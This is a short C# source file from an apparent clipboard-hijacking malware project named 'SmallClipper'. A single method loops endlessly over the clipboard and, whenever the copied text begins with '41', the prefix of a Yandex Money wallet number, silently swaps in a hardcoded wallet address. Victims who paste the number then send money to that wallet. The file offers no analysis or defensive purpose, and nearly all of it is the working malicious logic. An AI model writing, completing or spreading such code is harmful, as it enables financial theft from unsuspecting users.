using System;
using TextCopy;


namespace SmallClipper
{
    class YandexWallet
    {
        public void YandexClipper()
        {
            string yandex_wallet_address = "4100 1234 5678 9012";
            while (true)
            {
                string buffer = ClipboardService.GetText();
                if (!string.IsNullOrEmpty(buffer) && buffer.Substring(0, 2) == "41")
                {
                    ClipboardService.SetText(yandex_wallet_address);
                }
            }
        }
    }
}